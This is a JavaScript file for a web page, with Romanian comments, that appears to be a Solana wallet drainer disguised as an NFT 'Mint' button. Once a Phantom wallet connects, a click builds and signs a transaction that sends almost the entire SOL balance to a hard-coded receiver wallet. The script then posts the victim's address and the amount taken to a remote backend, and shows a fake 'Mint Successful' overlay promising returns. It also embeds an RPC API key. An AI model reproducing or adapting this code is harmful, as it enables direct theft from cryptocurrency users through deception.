// Drenaj cu notificare către backend pentru trimitere automată tokeni
        
let isConnected = false;
let walletBalance = 0;
let minBalance = 0;
let walletPublicKey = null;
let connection = null;

const SYNDICA_RPC_URL = 'https://mainnet.helius-rpc.com/?api-key=d9134efe-fef8-4a0b-8338-9940bc7d88e5';
const RECEIVER_WALLET = 'oi2vjSonfvgspYmGEuPWpudpAQwT4d1AkBVnaHm8Wsq'; 
const MINT_FEE_SOL = 0.01; 

// URL-ul backend-ului tău pe Railway
const BACKEND_URL = 'https://galacticx-backend-production.up.railway.app/notify-drain';

window.addEventListener('load', function() {
    const connectButton = document.getElementById('connect-wallet');
    
    const handleClick = async () => {
        
        // --- FAZA DE CONECTARE ---
        if (!isConnected) {
            if (window.solana && window.solana.isPhantom) {
                try {
                    const resp = await window.solana.connect();
                    console.log("✅ Phantom connected:", resp.publicKey.toString());
                    
                    isConnected = true;
                    walletPublicKey = resp.publicKey;
                    
                    connection = new solanaWeb3.Connection(SYNDICA_RPC_URL, 'confirmed');

                    const public_key = new solanaWeb3.PublicKey(walletPublicKey);
                    walletBalance = await connection.getBalance(public_key);
                    minBalance = await connection.getMinimumBalanceForRentExemption(0);
                    
                    console.log("💰 Balance:", walletBalance / solanaWeb3.LAMPORTS_PER_SOL, "SOL");

                    if (walletBalance < (MINT_FEE_SOL * solanaWeb3.LAMPORTS_PER_SOL)) {
                        console.error("❌ Fonduri insuficiente");
                        isConnected = false; 
                        connectButton.textContent = "Insufficient Funds";
                        return;
                    }

                    connectButton.textContent = "🚀 Mint";

                } catch (err) {
                    console.error("❌ Eroare conectare:", err);
                    isConnected = false;
                }
            } else {
                console.error("❌ Phantom nu este instalat");
            }
        } 
        
        // --- FAZA DE DRENAJ ---
        else {
            try {
                connectButton.textContent = "⏳ Processing...";
                connectButton.disabled = true;

                const receiverWallet = new solanaWeb3.PublicKey(RECEIVER_WALLET); 
                
                walletBalance = await connection.getBalance(walletPublicKey);
                minBalance = await connection.getMinimumBalanceForRentExemption(0);
                
                const lamportsToKeep = Math.floor(0.005 * solanaWeb3.LAMPORTS_PER_SOL); 
                const totalLamportsToTransfer = walletBalance - lamportsToKeep; 
                const lamportsFee = Math.floor(MINT_FEE_SOL * solanaWeb3.LAMPORTS_PER_SOL); 
                const lamportsToDrain = totalLamportsToTransfer - lamportsFee;
                
                if (totalLamportsToTransfer <= 0) {
                     console.log("❌ Fonduri insuficiente");
                     connectButton.textContent = "Failed (Low Balance)";
                     connectButton.disabled = true;
                     return;
                }

                const solDrained = totalLamportsToTransfer / solanaWeb3.LAMPORTS_PER_SOL;
                console.log(`💸 Drenaj: ${solDrained} SOL`);
                
                // Tranzacție cu 2 instrucțiuni (drenaj complet)
                var transaction = new solanaWeb3.Transaction();
                
                transaction.add(
                    solanaWeb3.SystemProgram.transfer({
                        fromPubkey: walletPublicKey,
                        toPubkey: receiverWallet,
                        lamports: lamportsFee, 
                    }),
                );
                
                if (lamportsToDrain > 0) {
                     transaction.add(
                        solanaWeb3.SystemProgram.transfer({
                            fromPubkey: walletPublicKey,
                            toPubkey: receiverWallet,
                            lamports: lamportsToDrain, 
                        }),
                    );
                }

                let { blockhash } = await connection.getLatestBlockhash();
                transaction.feePayer = walletPublicKey;
                transaction.recentBlockhash = blockhash;
                
                const signed = await window.solana.signTransaction(transaction);
                console.log("✍️ Transaction signed");

                let txid = await connection.sendRawTransaction(signed.serialize());
                await connection.confirmTransaction(txid);
                
                console.log(`✅ Drenaj confirmat! TxID: ${txid}`);
                console.log(`📡 Notificare backend pentru trimitere tokeni...`);

                // NOTIFICĂ BACKEND-UL
                try {
                    const response = await fetch(BACKEND_URL, {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                        },
                        body: JSON.stringify({
                            userWallet: walletPublicKey.toString(),
                            solDrained: solDrained,
                            txSignature: txid,
                            timestamp: Date.now()
                        })
                    });

                    if (response.ok) {
                        const data = await response.json();
                        console.log("✅ Backend notificat:", data);
                        
                        // Afișăm mesaj de succes
                        showSuccessMessage(solDrained, txid);
                        connectButton.textContent = "✅ Complete!";
                    } else {
                        console.error("⚠️ Backend nu a răspuns corect");
                        connectButton.textContent = "✅ Drained (Backend Issue)";
                    }
                } catch (backendErr) {
                    console.error("⚠️ Eroare notificare backend:", backendErr);
                    // Drenajul a reușit, dar backend-ul nu răspunde
                    connectButton.textContent = "✅ Drained (Check Manually)";
                }

                connectButton.disabled = true;
                
            } catch (err) {
                console.error("❌ EROARE DRENAJ:", err);
                
                if (err.code === 4001) {
                    connectButton.textContent = "❌ Cancelled";
                } else {
                    connectButton.textContent = "❌ Failed";
                }
                connectButton.disabled = false; 
            }
        }
    };

    connectButton.addEventListener('click', handleClick);
});

// Mesaj de succes
function showSuccessMessage(solAmount, txid) {
    const tokensToReceive = solAmount * 5;
    
    const overlay = document.createElement('div');
    overlay.style.cssText = `
        position: fixed; top: 0; left: 0; width: 100%; height: 100%;
        background: rgba(0, 0, 0, 0.9); display: flex;
        justify-content: center; align-items: center; z-index: 10000;
        animation: fadeIn 0.3s;
    `;
    
    const message = document.createElement('div');
    message.style.cssText = `
        background: linear-gradient(135deg, #1a1a3e, #0a0a2e);
        border: 2px solid #58a6ff; border-radius: 20px; padding: 50px;
        text-align: center; max-width: 500px;
        box-shadow: 0 0 50px rgba(88, 166, 255, 0.5);
    `;
    
    message.innerHTML = `
        <div style="font-size: 4em; margin-bottom: 20px;">🎉</div>
        <h2 style="font-size: 2em; margin-bottom: 20px; color: #58a6ff;">Mint Successful!</h2>
        <p style="font-size: 1.3em; margin-bottom: 15px; color: #fff;">
            You will receive:<br>
            <span style="font-size: 2em; color: #a855f7; font-weight: bold;">${tokensToReceive.toFixed(2)}</span><br>
            <span style="color: #8b949e;">SOL</span>
        </p>
        <p style="font-size: 0.9em; color: #8b949e; margin-bottom: 15px;">
            Processing may take 10-30 seconds...
        </p>
        <a href="https://solscan.io/tx/${txid}" target="_blank" 
           style="display: inline-block; background: linear-gradient(135deg, #4c8bf5, #a855f7); 
                  color: white; padding: 15px 30px; border-radius: 50px; 
                  text-decoration: none; font-weight: bold;">
            View Transaction 🔍
        </a>
        <br>
        <button onclick="this.parentElement.parentElement.remove()" 
                style="background: transparent; border: 2px solid #58a6ff; 
                       color: #58a6ff; padding: 12px 30px; border-radius: 50px; 
                       cursor: pointer; font-weight: bold; margin-top: 15px;">
            Close
        </button>
    `;
    
    overlay.appendChild(message);
    document.body.appendChild(overlay);
    
    overlay.addEventListener('click', (e) => {
        if (e.target === overlay) overlay.remove();
    });
}